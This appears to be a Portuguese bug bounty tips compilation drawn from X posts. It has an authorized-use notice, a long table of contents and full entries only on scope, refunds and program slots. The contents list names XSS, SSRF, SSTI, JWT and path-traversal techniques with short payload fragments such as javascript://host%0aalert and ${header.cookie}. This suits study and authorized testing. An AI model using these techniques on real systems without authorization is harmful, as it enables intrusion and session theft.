# 100 dicas de bug bounty a partir do X — volume 301–400

**Continuação do guia prático para hunters em HackerOne e Bugcrowd**

Pesquisa pública no X compilada em 8 de novembro de 2026 (America/Fortaleza).  
Texto em português brasileiro. Este volume acrescenta as fichas **301 a 400**. É um volume completo e novo; não substitui os anteriores.

O original permanece em `/workspace/100-dicas-bug-bounty-a-partir-do-x.pdf` e `.md` (não alterado).

---

## Aviso de escopo e uso autorizado (vale para todas as fichas deste volume)

Teste **somente** alvos com autorização explícita: programas de bug bounty ou VDP, laboratórios oficiais e aplicações suas. Escopo inclui operações, dados, intensidade, ferramentas e uso de IA. Exemplos são hipotéticos e usam contas, canários e dados que o hunter controla. Este guia **não** recomenda exfiltrar segredos, manter persistência, evadir WAF de borda ou limites como objetivo abusivo, nem causar impacto destrutivo. Testes de sanitizer e de contexto XSS do próprio app, com canário e evidência mínima, entram quando o post os sustenta. Técnicas dual-use (SSRF, command injection, SAML, LDAP) pedem evidência mínima e limpeza. Relatos no X não são prova universal.

A orientação ética global está aqui para não repetir o mesmo parágrafo em cada ficha.

---

## Como este volume foi feito

- **Origem:** leituras públicas no X (`search_posts_all`), com paginação da série textual do therceman, dorks do TakSec, metodologia de Rhynorater, InsiderPhD, stokfredrik, NahamSec e arquivo de plataformas (Bugcrowd, HackerOne, Intigriti).
- **Deduplicação:** cada ficha varia mecanismo, hipótese, procedimento de evidência, contexto material ou uma decisão metodológica real em relação às 001–300 e às irmãs deste volume. Não é reformulação nem combinação artificial vetor×endpoint.
- **Autores:** 22 autores distintos; autores diversificados; há concentração na série textual do @therceman e nas dorks do @TakSec, equilibrada com Rhynorater, InsiderPhD, NahamSec, stokfredrik, Bugcrowd, intigriti e outros (22 autores).
- **Posts:** 100 URLs únicas para 100 fichas. Fichas que compartilham um post o declaram (um tweet com várias teses independentes).
- **Fontes mais finas:** alguns posts (sobretudo roundups de write-ups) nomeiam a classe e apontam um artigo; o resumo fiel para no texto visível e a elaboração é do guia.
- **Imagens:** conteúdo técnico que existia só em card/imagem não foi inventado.
- **Sem testes em alvos reais, sem publicação, likes ou follows.**

---

## O que este volume acrescenta (leitura rápida)

Se você já leu as 001–300, priorize aqui:

1. **Posição e parser no XSS:** canário antes/depois/no lugar do valor (301); mXSS `select+style` (302); atributos partidos em comentários (306); `input type=image` quando `img` some (307); `img` com `src` aberto (308); `javascript://host` + quebra de linha (310); inventário de sinks `javascript:` (312); `createElement` com backticks (314); CSP com callback do Google `/o/oauth2/revoke` (315); `iframe srcdoc` após aspas (320); self-XSS + `localStorage` + login CSRF (321); `addEventListener("message"` (322); chaves de `localStorage` que refletem (323); hop JSON e `\u003c` (324); JSON + Firefox `;.html` (333).
2. **Allowlists, encoding e SSRF:** ponto ideográfico e `%2E` (303); UTF-8 overlong (313); GBK/multibyte (316); Location que vira `file://` no laboratório (327); SSRF cego sem impacto tende a informative (357); esquemas `gopher`/`dict`/`sftp` para alcançabilidade, sem armar Redis de produção (359); dorks de parâmetros SSRF (377).
3. **JWT, EL, upload, cache e pagamentos:** checklist JWT além de `alg=none` (330); JSP EL `${2*2}` (319); lista de extensões de upload (309); SSTI `7*7` por dialeto (311); cabeçalhos da resposta como pistas de cache poisoning (318); cartões de teste Stripe em produção com evidência mínima (331); path param `/..;/` nginx/Tomcat (332); confusion de dependência preferindo reportar pacote ausente (325); SpEL com leitura mínima em Base64 (386).
4. **Recon e dorks (TakSec e afins):** `inurl:return_to` (304); docs marcados forbidden (305); Trace.axd (317); CodePen/JSFiddle/pastebin (328); Arjun (334); reports públicos do H1 (360); parâmetros `q/s/search` (361); confirmar OR e só então trocar o destino (362); PDF que parseia HTML além do iframe (363); origens CSP órfãs (365); Amass default vs configurado (368); swagger/api-docs (374); `site:alvo.*` em todos os TLD (375); `ext:php inurl:&` (376) versus `ext:php` raso (394); config/env/backup/admin (378); subdomínios profundos (379); PII em query string (380); extensões legadas (381); parâmetros de OR (382); achar programas (383); fluxo subtrativo de dork (384); Sidekiq exposto (385); motores além do Google (390); arquivo OpenBugBounty (395).
5. **Metodologia e porção de escopo (Rhynorater, InsiderPhD, stok, NahamSec):** featureFlag via match-and-replace (335); método postMessage com artigo complementar (336); configurar tudo e ler a documentação (337); escolher a sua fatia de um escopo enorme (338); LHE — expandir para afetar o in-scope (339); reembolso no suporte amplia superfície paga (340); CVSS vs OWASP Risk Rating (341); se estava in-scope e patcharam, pague ao menos um low (342); CSRF encadeado com XSS POST (343); deixar programas inativos antes de recusar convites (344); anotar reações (348); triagem é cota e velocidade (349); passar pela triagem antes de apelar (350); suporte oficial, não DM no X (351); civilidade (352); sistema de notas (353); pipeline ponta a ponta (356); hosts internos no GitHub pedem cadeia (358); não se apoiar só em HTTP 200 (355); um estágio em access control antes de XSS exótico (387); labs de DeFi antes da mainnet (392); copiar estrutura de notas, não assediar (396).
6. **Relatório, taxonomia e cuidado com o hunter:** playbook de seis pontos (347); tabela de severidade do programa versus VRT (371); VRT aberta a contribuição (389); duplicata significa hipótese válida (393); apelo com ID no canal oficial (397); RFC 9700 e `attacker.com/.example.com` (398); ficar in-scope E caçar o que ainda paga (399); pedir correção de rótulo OOS versus duplicata (400); burnout (369); SLO de triagem na escolha de programa (370); considerações de segurança das RFC (345); IDN para XSS/SSRF com limite de tamanho (354); HTML5 `ping` quando não há CSRF e o CSP é permissivo (366); `\url{javascript:...}` em LaTeX (367); mercado de bypasses de correções (364); Bash e JS para recon e PoC (372); PHP para ler plugin WordPress (373); um one-liner que você não entende não se executa (326).

---

## Sumário

### Programas, escopo e autorização

- [339. Em live hacking, o escopo costuma ser flexível: expanda a superfície e use bugs para atingir o ativo in-scope](#-339-em live hacking, o escopo costuma ser flexível: expanda a superfície e use bugs para atingir o ativo in-scope)
- [340. Assinatura ou compra de teste: pedir reembolso ao suporte costuma ser normal e amplia o que você pode configurar](#-340-assinatura ou compra de teste: pedir reembolso ao suporte costuma ser normal e amplia o que você pode configurar)
- [344. Antes de recusar convites novos, saia primeiro dos programas antigos/inativos — a cota de slots é um recurso](#-344-antes de recusar convites novos, saia primeiro dos programas antigos/inativos — a cota de slots é um recurso)
- [370. Plataformas começaram a mostrar quais programas cumprem SLO de triagem — use isso para escolher onde gastar tempo](#-370-plataformas começaram a mostrar quais programas cumprem slo de triagem — use isso para escolher onde gastar tempo)
- [383. Dork para achar programas ('submit vulnerability report', 'powered by bugcrowd/hackerone') — com exclusões para reduzir ruído](#-383-dork para achar programas ('submit vulnerability report', 'powered by bugcrowd/hackerone') — com exclusões para reduzir ruído)
- [399. Ficar in-scope e caçar o que é de alta severidade e ainda não foi reportado — as duas metades juntas, não uma só](#-399-ficar in-scope e caçar o que é de alta severidade e ainda não foi reportado — as duas metades juntas, não uma só)

### Reconhecimento e superfície

- [304. Dork inurl:return_to no próprio domínio: inventário de redirects e reflexões que já existem](#-304-dork inurl:return_to no próprio domínio: inventário de redirects e reflexões que já existem)
- [317. Em app ASP.NET, /Trace.axd (e dorks inurl:trace.axd) pode expor o histórico de requests](#-317-em app asp.net, /trace.axd (e dorks inurl:trace.axd) pode expor o histórico de requests)
- [325. Dependency confusion: se o código importa um pacote que não existe no registro público, isso já é o relatório — o pingback é evidência mínima](#-325-dependency confusion: se o código importa um pacote que não existe no registro público, isso já é o relatório — o pingback é evidência mínima)
- [328. CodePen, JSFiddle, pastebin e editores online indexam snippets com o nome da empresa — dorkue o domínio autorizado](#-328-codepen, jsfiddle, pastebin e editores online indexam snippets com o nome da empresa — dorkue o domínio autorizado)
- [334. Parâmetros escondidos existem: uma ferramenta como Arjun (ou equivalente) descobre query strings que a UI não mostra](#-334-parâmetros escondidos existem: uma ferramenta como arjun (ou equivalente) descobre query strings que a ui não mostra)
- [355. Recon que só olha HTTP 200 deixa loot para trás: faça flyover de todos os hosts da sua wordlist curada](#-355-recon que só olha http 200 deixa loot para trás: faça flyover de todos os hosts da sua wordlist curada)
- [358. Hosts internos da empresa no GitHub são informação: em geral você precisa encadear (por exemplo com SSRF) para ter o que reportar](#-358-hosts internos da empresa no github são informação: em geral você precisa encadear (por exemplo com ssrf) para ter o que reportar)
- [360. Dork em reports públicos do HackerOne com o domínio do alvo: XSS 'já corrigida' e open redirects ainda vivos viram gadget](#-360-dork em reports públicos do hackerone com o domínio do alvo: xss 'já corrigida' e open redirects ainda vivos viram gadget)
- [361. Dork de parâmetros clássicos de XSS (q, s, search, query, lang, keyword) no domínio autorizado](#-361-dork de parâmetros clássicos de xss (q, s, search, query, lang, keyword) no domínio autorizado)
- [362. Dork não acha open redirect sozinho: abra o resultado, confirme o Location e só então troque o destino para um canário seu](#-362-dork não acha open redirect sozinho: abra o resultado, confirme o location e só então troque o destino para um canário seu)
- [368. Amass no default não é 'usei Amass': configurar a ferramenta muda o mapa de subdomínios](#-368-amass no default não é 'usei amass': configurar a ferramenta muda o mapa de subdomínios)
- [374. Dork de API docs (apidocs, swagger, api-explorer) no domínio autorizado descobre superfícies que a UI não mostra](#-374-dork de api docs (apidocs, swagger, api-explorer) no domínio autorizado descobre superfícies que a ui não mostra)
- [375. site:alvo.* lista o nome em outros TLDs — marcas esquecem o .net, o .io e o país vizinho](#-375-site:alvo.* lista o nome em outros tlds — marcas esquecem o .net, o .io e o país vizinho)
- [376. ext:php inurl:& no domínio autorizado acha páginas PHP que já recebem parâmetros — candidatos a reflexão e lógica](#-376-ext:php inurl:& no domínio autorizado acha páginas php que já recebem parâmetros — candidatos a reflexão e lógica)
- [377. Dork de parâmetros clássicos de SSRF (http, proxy, html, data, resource) no domínio autorizado](#-377-dork de parâmetros clássicos de ssrf (http, proxy, html, data, resource) no domínio autorizado)
- [378. Dork inurl:config|env|setting|backup|admin no domínio autorizado — alta densidade de painéis e resíduos](#-378-dork inurl:config|env|setting|backup|admin no domínio autorizado — alta densidade de painéis e resíduos)
- [379. site:*.*.*.alvo.com revela subdomínios profundos que o site:alvo.com comum esconde](#-379-site:*.*.*.alvo.com revela subdomínios profundos que o site:alvo.com comum esconde)
- [380. URLs indexadas com email=, phone=, name= ou user= são candidatas a PII em query string e a IDOR](#-380-urls indexadas com email=, phone=, name= ou user= são candidatas a pii em query string e a idor)
- [381. ext:jsp|asp|aspx|pl|cfm|py|rb no domínio autorizado aponta backends legados ainda servidos](#-381-ext:jsp|asp|aspx|pl|cfm|py|rb no domínio autorizado aponta backends legados ainda servidos)
- [382. Dork de parâmetros de open redirect (page, url, return, next, redir, redirect, target) — o inventário amplo depois do return_to](#-382-dork de parâmetros de open redirect (page, url, return, next, redir, redirect, target) — o inventário amplo depois do return_to)
- [384. Fluxo de dork: comece com site:domínio, vá subtraindo (-www, -shop, -ir…) até sobrar o que é interessante](#-384-fluxo de dork: comece com site:domínio, vá subtraindo (-www, -shop, -ir…) até sobrar o que é interessante)
- [385. Instância Sidekiq (e filas web parecidas) aberta na internet já foi bounty: procure o painel, não só o '200 da home'](#-385-instância sidekiq (e filas web parecidas) aberta na internet já foi bounty: procure o painel, não só o '200 da home')
- [390. Existe um repositório de motores de busca além do Google (certs, devices, código, histórico, creds) — o mapa muda quando você troca o índice](#-390-existe um repositório de motores de busca além do google (certs, devices, código, histórico, creds) — o mapa muda quando você troca o índice)
- [394. site:alvo ext:php (o dork que o autor diz usar sempre) ainda encontra backends PHP quando a SPA atual escondeu os links](#-394-site:alvo ext:php (o dork que o autor diz usar sempre) ainda encontra backends php quando a spa atual escondeu os links)
- [395. OpenBugBounty e arquivos públicos de XSS/OR antigos são outro corpus — não o mesmo que reports do HackerOne](#-395-openbugbounty e arquivos públicos de xss/or antigos são outro corpus — não o mesmo que reports do hackerone)

### Metodologia manual

- [305. Na documentação, o que está marcado como proibido é lista de casos de teste — não só texto institucional](#-305-na documentação, o que está marcado como proibido é lista de casos de teste — não só texto institucional)
- [335. Strings featureFlag/flag no HTML: times fazem A/B e às vezes basta virar false→true (ou acrescentar um valor) para ganhar superfície](#-335-strings featureflag/flag no html: times fazem a/b e às vezes basta virar false→true (ou acrescentar um valor) para ganhar superfície)
- [337. Deixe o pedaço de escopo que você escolheu no estado mais configurado possível, leia a documentação toda e reserve 3× o tempo](#-337-deixe o pedaço de escopo que você escolheu no estado mais configurado possível, leia a documentação toda e reserve 3× o tempo)
- [338. Em escopo enorme (especialmente LHE), escolha uma fatia e vire especialista — cobertura rasa de tudo mata o rendimento](#-338-em escopo enorme (especialmente lhe), escolha uma fatia e vire especialista — cobertura rasa de tudo mata o rendimento)
- [345. RFC como ferramenta: vá direto a Security Considerations e procure onde a implementação diverge da especificação](#-345-rfc como ferramenta: vá direto a security considerations e procure onde a implementação diverge da especificação)
- [348. Nas notas, registre a reação — não só o fato: é fácil explorar? em que contextos você já viu isso? como se chegam às precondições?](#-348-nas notas, registre a reação — não só o fato: é fácil explorar? em que contextos você já viu isso? como se chegam às precondições?)
- [353. Um sistema de notas (leitura numa fila, ideias num zettel, projetos noutro lugar) é método, não fetiche de app](#-353-um sistema de notas (leitura numa fila, ideias num zettel, projetos noutro lugar) é método, não fetiche de app)
- [356. Um pipeline de caça cabe num parágrafo: mapa, recon, fingerprint, proxy, contas diferentes, APIs, mobile, anomalias, relatório](#-356-um pipeline de caça cabe num parágrafo: mapa, recon, fingerprint, proxy, contas diferentes, apis, mobile, anomalias, relatório)
- [364. Existe mercado para bypass de correção: XSS e SSRF 'já patchados' merecem um segundo olhar](#-364-existe mercado para bypass de correção: xss e ssrf 'já patchados' merecem um segundo olhar)
- [373. PHP continua relevante: WordPress e a maior parte das extensões são código aberto — ler esse código acha bugs que o scanner não vê](#-373-php continua relevante: wordpress e a maior parte das extensões são código aberto — ler esse código acha bugs que o scanner não vê)
- [387. Como iniciante, comece por bugs de controle de acesso — empresas assumem que ninguém vai pedir o que não é delas](#-387-como iniciante, comece por bugs de controle de acesso — empresas assumem que ninguém vai pedir o que não é delas)
- [392. Habilidades de cripto/DeFi praticam-se em labs oficiais (o post cita damnvulnerabledefi) — não na mainnet do programa sem autorização explícita](#-392-habilidades de cripto/defi praticam-se em labs oficiais (o post cita damnvulnerabledefi) — não na mainnet do programa sem autorização explícita)
- [396. Copiar a estrutura das notas de alguém é legítimo; cobrar o download das notas completas (ou assediar por elas) não é](#-396-copiar a estrutura das notas de alguém é legítimo; cobrar o download das notas completas (ou assediar por elas) não é)

### APIs e GraphQL

- [311. Inventário de dialetos SSTI: se 7*7 vira 49, você tem avaliação de template — ainda não RCE](#-311-inventário de dialetos ssti: se 7*7 vira 49, você tem avaliação de template — ainda não rce)
- [319. SSTI em JSP/EL: ${2*2} detecta; ${header.cookie} demonstra impacto com o cookie da sua própria sessão](#-319-ssti em jsp/el: ${2*2} detecta; ${header.cookie} demonstra impacto com o cookie da sua própria sessão)
- [329. ORDER BY / orderby= é um dos melhores lugares para testar SQLi — a cláusula já espera identificadores, não só literais](#-329-order by / orderby= é um dos melhores lugares para testar sqli — a cláusula já espera identificadores, não só literais)
- [386. SpEL sem RCE: dá para demonstrar impacto lendo um arquivo inofensivo da própria aplicação (por exemplo cmdline) em Base64](#-386-spel sem rce: dá para demonstrar impacto lendo um arquivo inofensivo da própria aplicação (por exemplo cmdline) em base64)

### Lógica de negócio, pagamentos e estados

- [331. Em produção, cartões de teste/demo (Stripe e afins) não deveriam concluir compra — evidência é uma autorização de $0 no seu laboratório, não um produto grátis](#-331-em produção, cartões de teste/demo (stripe e afins) não deveriam concluir compra — evidência é uma autorização de $0 no seu laboratório, não um produto grátis)

### Sessão, OAuth e ATO

- [321. Self-XSS vira stored se um valor no localStorage reflete e um login CSRF faz a vítima entrar na sua conta](#-321-self-xss vira stored se um valor no localstorage reflete e um login csrf faz a vítima entrar na sua conta)
- [330. Checklist JWT: além de alg=none, verifique segredo vazado, ausência de verificação, token eterno, emissão no cliente, RS256→HS256 e JWKS](#-330-checklist jwt: além de alg=none, verifique segredo vazado, ausência de verificação, token eterno, emissão no cliente, rs256→hs256 e jwks)
- [398. Allowlist OAuth do tipo *.example.com pode aceitar attacker.com/.example.com — o host efetivo é o do atacante (RFC 9700)](#-398-allowlist oauth do tipo *.example.com pode aceitar attacker.com/.example.com — o host efetivo é o do atacante (rfc 9700))

### XSS e cliente

- [301. No XSS, teste o canário antes, depois e no lugar do valor original — às vezes só uma posição quebra o contexto](#-301-no xss, teste o canário antes, depois e no lugar do valor original — às vezes só uma posição quebra o contexto)
- [302. mXSS com select+style: o browser descarta o style; o sanitizer pode achar que o que está dentro é seguro](#-302-mxss com select+style: o browser descarta o style; o sanitizer pode achar que o que está dentro é seguro)
- [306. Parta atributos HTML entre várias entradas (posts ou comentários) quando o filtro olha cada uma isolada](#-306-parta atributos html entre várias entradas (posts ou comentários) quando o filtro olha cada uma isolada)
- [307. Quando atributos de img são removidos, input type=image ainda é um elemento com src](#-307-quando atributos de img são removidos, input type=image ainda é um elemento com src)
- [308. img com src aberto (sem aspas fechadas) pode vazar o que vem depois no HTML da página](#-308-img com src aberto (sem aspas fechadas) pode vazar o que vem depois no html da página)
- [310. Se a allowlist exige um scheme 'http(s)', javascript://host%0aalert ainda pode ser um URL aceito](#-310-se a allowlist exige um scheme 'http(s)', javascript://host%0aalert ainda pode ser um url aceito)
- [312. Onde o scheme javascript: ainda entra: href, iframe src, form action e button formaction (embed/object no Firefox)](#-312-onde o scheme javascript: ainda entra: href, iframe src, form action e button formaction (embed/object no firefox))
- [313. UTF-8 overlong (%C0%8A, %C0%BC…) é outro alfabeto para bytes que o filtro já bloqueou em ASCII](#-313-utf-8 overlong (%c0%8a, %c0%bc…) é outro alfabeto para bytes que o filtro já bloqueou em ascii)
- [314. Quando () estão bloqueados no sink JS, createElement com backticks e append template ainda montam um script](#-314-quando () estão bloqueados no sink js, createelement com backticks e append template ainda montam um script)
- [315. CSP que permite um domínio Google pode reabrir um callback JSONP antigo (/o/oauth2/revoke?callback=)](#-315-csp que permite um domínio google pode reabrir um callback jsonp antigo (/o/oauth2/revoke?callback=))
- [316. GBK/multibyte (嘊, 嘍, 嘾…) pode reconstituir CR, LF, < e aspas depois de um decoder de charset legado](#-316-gbk/multibyte (嘊, 嘍, 嘾…) pode reconstituir cr, lf, < e aspas depois de um decoder de charset legado)
- [320. Aspas não escapadas num iframe src: srcdoc pode virar o documento do iframe](#-320-aspas não escapadas num iframe src: srcdoc pode virar o documento do iframe)
- [322. Busque no JS por addEventListener("message"): handlers de postMessage são sinks tão reais quanto innerHTML](#-322-busque no js por addeventlistener("message"): handlers de postmessage são sinks tão reais quanto innerhtml)
- [323. Chaves do localStorage que refletem para o usuário logado transformam um XSS refletido em stored na origem](#-323-chaves do localstorage que refletem para o usuário logado transformam um xss refletido em stored na origem)
- [324. Input que passa por JSON antes do HTML: < literal vira string; \u003c pode reaparecer como tag depois do parse](#-324-input que passa por json antes do html: < literal vira string; \u003c pode reaparecer como tag depois do parse)
- [333. XSS num endpoint JSON: no Firefox, sufixar ;.html pode fazer o browser tratar a resposta como HTML](#-333-xss num endpoint json: no firefox, sufixar ;.html pode fazer o browser tratar a resposta como html)
- [336. postMessage merece um método, não um payload aleatório: o autor publicou um braindump específico (artigo complementar)](#-336-postmessage merece um método, não um payload aleatório: o autor publicou um braindump específico (artigo complementar))
- [343. XSS via POST ganha impacto — e deixa de exigir clique da vítima — se você o encadear com CSRF](#-343-xss via post ganha impacto — e deixa de exigir clique da vítima — se você o encadear com csrf)
- [346. Pontos de reflexão de XSS não são só o parâmetro da URL: olhe cookies, headers, query e o body](#-346-pontos de reflexão de xss não são só o parâmetro da url: olhe cookies, headers, query e o body)
- [354. IDN e truques Unicode encurtam domínios para XSS com limite de tamanho e também testam validação de URL/SSRF](#-354-idn e truques unicode encurtam domínios para xss com limite de tamanho e também testam validação de url/ssrf)
- [365. Leia os hosts permitidos na CSP: domínio ou bucket não reclamado, ou file hosting amplo, pode reabrir script-src](#-365-leia os hosts permitidos na csp: domínio ou bucket não reclamado, ou file hosting amplo, pode reabrir script-src)
- [366. XSS onde há CSP e não há CSRF: o atributo ping de um <a> faz POST e pode mudar senha ou estado sem script](#-366-xss onde há csp e não há csrf: o atributo ping de um <a> faz post e pode mudar senha ou estado sem script)
- [367. Em contextos LaTeX/TeX, \url{javascript:...} é um sink de URL tão real quanto href](#-367-em contextos latex/tex, \url{javascript:...} é um sink de url tão real quanto href)
- [388. postMessage para window.opener/parent com origin '*' + página embeddável e SameSite fraco: o iframe lê o que era 'interno'](#-388-postmessage para window.opener/parent com origin '*' + página embeddável e samesite fraco: o iframe lê o que era 'interno')
- [391. Para stored XSS, uma ferramenta de callback (o post cita toxssin) mostra o que a sessão realmente expõe — use só a sua](#-391-para stored xss, uma ferramenta de callback (o post cita toxssin) mostra o que a sessão realmente expõe — use só a sua)

### SSRF e validação de impacto

- [303. Ponto ideográfico (。) e ponto percent-encoded (%2E) são outros 'dots' para testar allowlists de URL](#-303-ponto ideográfico (。) e ponto percent-encoded (%2e) são outros 'dots' para testar allowlists de url)
- [327. SSRF que proíbe file:// direto às vezes segue um Location seu até file:/// — teste com evidência mínima no laboratório](#-327-ssrf que proíbe file:// direto às vezes segue um location seu até file:/// — teste com evidência mínima no laboratório)
- [357. SSRF cego sem impacto demonstrado costuma cair como informative — prove o que o servidor alcançou, não só o DNS](#-357-ssrf cego sem impacto demonstrado costuma cair como informative — prove o que o servidor alcançou, não só o dns)
- [359. SSRF cego: gopher, dict e sftp são protocolos que o autor usou para sair do 'meh' e chegar a um PoC](#-359-ssrf cego: gopher, dict e sftp são protocolos que o autor usou para sair do 'meh' e chegar a um poc)
- [363. Geradores de PDF parseiam HTML e puxam recursos externos: SSRF e XSS cabem no mesmo recurso, não só no iframe](#-363-geradores de pdf parseiam html e puxam recursos externos: ssrf e xss cabem no mesmo recurso, não só no iframe)

### Uploads, cache, CORS e outros vetores

- [309. Lista de truques de extensão (html., %00, %23, tar.gz#file.html) quando o filtro de upload olha o sufixo](#-309-lista de truques de extensão (html., %00, %23, tar.gz#file.html) quando o filtro de upload olha o sufixo)
- [318. No cache poisoning, colha os headers da resposta e reenvie-os no pedido — o que refletiu pode ser chave não nomeada](#-318-no cache poisoning, colha os headers da resposta e reenvie-os no pedido — o que refletiu pode ser chave não nomeada)
- [332. nginx na frente do Tomcat: /..;/ no path pode atravessar o mapeamento do proxy e cair noutro contexto](#-332-nginx na frente do tomcat: /..;/ no path pode atravessar o mapeamento do proxy e cair noutro contexto)

### Evidência, relatório e triagem

- [341. CVSS já é criticado; a metodologia de risco da OWASP, no relato do autor, pune o uso de Burp — conheça o sistema que o programa realmente usa](#-341-cvss já é criticado; a metodologia de risco da owasp, no relato do autor, pune o uso de burp — conheça o sistema que o programa realmente usa)
- [342. Se o ativo está in-scope e o time mudou código por causa do seu relatório, pagar pelo menos um low é a regra geral que o autor defende](#-342-se o ativo está in-scope e o time mudou código por causa do seu relatório, pagar pelo menos um low é a regra geral que o autor defende)
- [347. Relatórios demoram ou caem não só pelo bug fraco, mas pelo texto pouco claro — um playbook de seis pontos cabe num relatório que a triagem consegue ler](#-347-relatórios demoram ou caem não só pelo bug fraco, mas pelo texto pouco claro — um playbook de seis pontos cabe num relatório que a triagem consegue ler)
- [349. Triagem não é 'hacking divertido': é cota, estado final rápido e próximo ticket — escreva para quem está nessa fila](#-349-triagem não é 'hacking divertido': é cota, estado final rápido e próximo ticket — escreva para quem está nessa fila)
- [350. Todo mundo deveria passar uma temporada em triagem antes de apelar submissões — o outro lado muda o que você considera 'óbvio'](#-350-todo mundo deveria passar uma temporada em triagem antes de apelar submissões — o outro lado muda o que você considera 'óbvio')
- [351. Problema com um relatório não se resolve em DM no X para o CTO: use o canal oficial, que tem rastros e SLA](#-351-problema com um relatório não se resolve em dm no x para o cto: use o canal oficial, que tem rastros e sla)
- [352. Civilidade no ticket não é etiqueta vazia: clientes ajudam menos quando o hunter é abusivo](#-352-civilidade no ticket não é etiqueta vazia: clientes ajudam menos quando o hunter é abusivo)
- [371. Se o programa publica tabela própria de severidade, cite-a — a VRT da plataforma pode não ser a regra que o cliente paga](#-371-se o programa publica tabela própria de severidade, cite-a — a vrt da plataforma pode não ser a regra que o cliente paga)
- [389. A VRT da Bugcrowd é aberta e comunitária: se a taxonomia não descreve o seu caso, você pode propor mudança — além de citar a tabela do programa](#-389-a vrt da bugcrowd é aberta e comunitária: se a taxonomia não descreve o seu caso, você pode propor mudança — além de citar a tabela do programa)
- [393. Duplicata significa que você achou algo válido — o desânimo é sobre a fila, não sobre a sua leitura do alvo](#-393-duplicata significa que você achou algo válido — o desânimo é sobre a fila, não sobre a sua leitura do alvo)
- [397. Para apelar uma submissão, use o fluxo oficial com o ID do report — não uma menção solta no X](#-397-para apelar uma submissão, use o fluxo oficial com o id do report — não uma menção solta no x)
- [400. Se o ticket fechou como out-of-scope mas era duplicata (ou o contrário), peça a correção do rótulo — o estado fica no seu histórico](#-400-se o ticket fechou como out-of-scope mas era duplicata (ou o contrário), peça a correção do rótulo — o estado fica no seu histórico)

### Produtividade, automação segura e IA

- [326. Não execute dica de uma linha que você não entende — inclusive as que parecem 'preparar a máquina'](#-326-não execute dica de uma linha que você não entende — inclusive as que parecem 'preparar a máquina')
- [369. Burnout no bounty costuma ser desequilíbrio de autonomia, maestria e propósito — não só 'falta de luck'](#-369-burnout no bounty costuma ser desequilíbrio de autonomia, maestria e propósito — não só 'falta de luck')
- [372. Vale aprender Bash — e uma linguagem como JavaScript/Node — para automação de recon e para PoCs client-side](#-372-vale aprender bash — e uma linguagem como javascript/node — para automação de recon e para pocs client-side)

---

## Programas, escopo e autorização

### 339. Em live hacking, o escopo costuma ser flexível: expanda a superfície e use bugs para atingir o ativo in-scope

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** A 299 diz: se o efeito chega no in-scope, reporte mesmo com origem OOS. Esta é a estratégia de caça no evento: procurar propositalmente cadeias que tragam um ativo estreito para o seu alcance, sem fingir que OOS virou in-scope sozinho. Complementares: 299 é política de reporte; 339 é como jogar quando a lista publicada é curta.

**Quando se aplica.** Em LHE ou programa com poucos hosts mas muitas integrações, CDNs e IdPs.

**Como validar em alvo autorizado ou laboratório.** 1) Mapeie o que toca o host in-scope (OAuth, webhooks, preview, DNS). 2) Teste essas bordas com as suas contas. 3) No relatório, deixe origem e efeito explícitos, como na 299. 4) Não 'expanda' para ativos que a política exclui de forma absoluta.

**Exemplo hipotético.** Hipótese: o LHE lista só app.alvo.example. Um preview OOS busca URLs e devolve conteúdo do app. Você reporta a cadeia com efeito no in-scope.

**Evidência e critério de sucesso.** A prova do efeito no ativo listado e a transparência sobre a origem.

**Armadilha e falso positivo.** 'Escopo flexível' no LHE não é carta branca fora do evento regular. Leia as regras daquele programa.

**Fonte no X.** [@Rhynorater — 25/10/2023 — post](https://x.com/Rhynorater/status/1717147918975582291)

*Resumo fiel do post:* @Rhynorater resume lições de dois LHEs: não há ambiente igual para aprender; uma das takeaways é 'Scope is flexible' — quando o escopo é estreito, expanda a superfície de ataque e use bugs para afetar ativos in-scope.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 340. Assinatura ou compra de teste: pedir reembolso ao suporte costuma ser normal e amplia o que você pode configurar

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** Muitos fluxos (SSO pago, export, limites de plano) só existem depois do checkout. Usar o suporte do próprio alvo para estornar um teste de valor baixo é o caminho civilizado para a 337 (configure everything) e a 218 (apps pagos). A 218 nota apps pagos/setup manual. Esta acrescenta o passo concreto do reembolso via suporte, no texto do post.

**Quando se aplica.** Quando um plano pago está claramente no escopo e a política não proíbe compras de teste.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme na policy se transações são permitidas. 2) Compre o menor plano, com cartão seu, só o necessário. 3) Teste a superfície nova. 4) Peça o refund pelo canal oficial, como o post sugere. 5) Não abuse com várias compras.

**Exemplo hipotético.** Hipótese: o plano Team libera SCIM. Você assina um mês, testa SCIM com contas suas, e pede o estorno ao suporte com o número do pedido.

**Evidência e critério de sucesso.** O pedido, os testes e o protocolo de refund.

**Armadilha e falso positivo.** Chargeback agressivo ou 'teste' de alto valor sem pedido de estorno vira problema seu, não do programa.

**Fonte no X.** [@Rhynorater — 17/05/2024 — post](https://x.com/Rhynorater/status/1791649271592169524)

*Resumo fiel do post:* @Rhynorater: o interessante é que você também pode simplesmente obter um reembolso — basta mandar mensagem ao suporte; não é grande coisa e realmente amplia o escopo.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 344. Antes de recusar convites novos, saia primeiro dos programas antigos/inativos — a cota de slots é um recurso

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** Plataformas limitam quantos programas privados você mantém. Recusar o convite fresco e ficar com um programa que você não toca há meses é escolher o slot errado. Decisão operacional de portfólio, distinta de 020 (profundidade num alvo) e de 245 (programa pausado).

**Quando se aplica.** Quando chega um convite novo e a UI avisa que você está no limite, ou quando você revisa o dashboard trimestralmente.

**Como validar em alvo autorizado ou laboratório.** 1) Liste os privados por último relatório e último acesso. 2) Saia dos inativos. 3) Só então aceite ou recuse o convite novo. 4) Não abandone no meio de uma mediação aberta.

**Exemplo hipotético.** Hipótese: você tem 12 privados, 8 sem atividade em seis meses, e recusou dois convites 'por falta de vaga'. A ordem certa era liberar os 8.

**Evidência e critério de sucesso.** A sua lista de último acesso — não precisa ir para o relatório, é higiene.

**Armadilha e falso positivo.** Sair de um programa no qual você tem um relatório aberto pode complicar a conversa. Resolva o ticket primeiro.

**Fonte no X.** [@NahamSec — 04/11/2019 — post](https://x.com/NahamSec/status/1191410701220212736)

